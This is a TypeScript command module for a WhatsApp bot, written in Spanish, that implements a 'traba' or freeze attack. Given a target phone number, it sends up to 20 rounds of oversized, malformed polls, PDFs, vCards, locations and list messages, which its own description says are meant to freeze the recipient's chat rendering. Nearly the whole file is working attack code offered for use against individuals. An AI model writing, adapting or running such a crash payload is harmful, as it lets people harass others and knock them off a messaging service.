export const command = ['traba', 'freeze'];
export const category = 'tools';
export const description = 'Envía un mensaje estructural fuera de rango que traba el render del chat.';
export const owner = true;

const dormir = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));

function pollRoto() {
    return { poll: {
        name: `Encuesta ${Date.now()} ` + '𝔁'.repeat(2000),
        values: Array.from({ length: 220 }, (_, i) => `${i} ${'▓'.repeat(70)}`),
        selectableCount: 1,
    } };
}

function docRoto() {
    return {
        document: Buffer.from('%PDF-1.4\n' + '%'.repeat(4000) + '\n%%EOF'),
        fileName: 'a'.repeat(900) + '.pdf',
        mimetype: 'application/pdf',
        caption: 'c'.repeat(2500),
    };
}

function cardRoto() {
    return { contacts: {
        displayName: 'C'.repeat(600),
        contacts: [{
            vcard: 'BEGIN:VCARD\nVERSION:3.0\nN:' + ';'.repeat(400) +
                   '\nFN:' + 'A'.repeat(7000) +
                   '\nTEL;type=CELL;type=VOICE;waid=5215512345678:+52 155 1234 5678\nEND:VCARD',
        }],
    } };
}

function locRoto() {
    return { location: {
        degreesLatitude: 19.4326,
        degreesLongitude: -99.1332,
        name: 'N'.repeat(4000),
        address: 'D'.repeat(4000),
    } };
}

function listaRota() {
    return { list: {
        title: 'Lista',
        buttonText: 'abrir',
        sections: [{
            title: 's',
            rows: Array.from({ length: 140 }, (_, i) => ({
                title: `r${i} ${'▒'.repeat(40)}`,
                description: 'd'.repeat(300),
                rowId: String(i),
            })),
        }],
    } };
}

export default async function (sock: any, msg: any, extra: any) {
    const args: string[] = extra?.args ?? [];
    const num = (args[0] || '').replace(/[^\d]/g, '');
    if (num.length < 8) {
        return msg.reply('Uso: .traba 5215512345678 [poll|doc|card|loc|list|all] [veces]');
    }

    const jid = `${num}@s.whatsapp.net`;
    const modo = (args[1] || 'poll').toLowerCase();
    const veces = Math.min(Number(args[2]) || 1, 20);

    try {
        await sock.sendMessage(jid, { text: '💥' });
    } catch (e: any) {
        return msg.reply(`❌ no tiene WhatsApp: ${e?.message || e}`);
    }

    const mapa: Record<string, () => any> = {
        poll: pollRoto, doc: docRoto, card: cardRoto, loc: locRoto, list: listaRota,
    };

    const lote = modo === 'all' ? Object.keys(mapa) : [modo];
    if (!lote.every((k) => mapa[k])) return msg.reply(`❌ modo inválido. Opciones: ${Object.keys(mapa).join(', ')}, all`);

    await msg.reply(`▶️ ${jid} · ${modo} x${veces}`);
    sock.presenceSubscribe?.(jid).catch(() => {});

    let n = 0;
    for (let v = 0; v < veces; v++) {
        for (const k of lote) {
            try {
                await sock.sendMessage(jid, mapa[k]());
                n++;
            } catch (e: any) {
                await sock.sendMessage(msg.from, { text: `⚠️ ${k}: ${e?.message || e}` }).catch(() => {});
            }
            await dormir(800);
        }
    }

    await sock.sendMessage(msg.from, { text: `🏁 ${n} mensajes estructurales` }).catch(() => {});
}
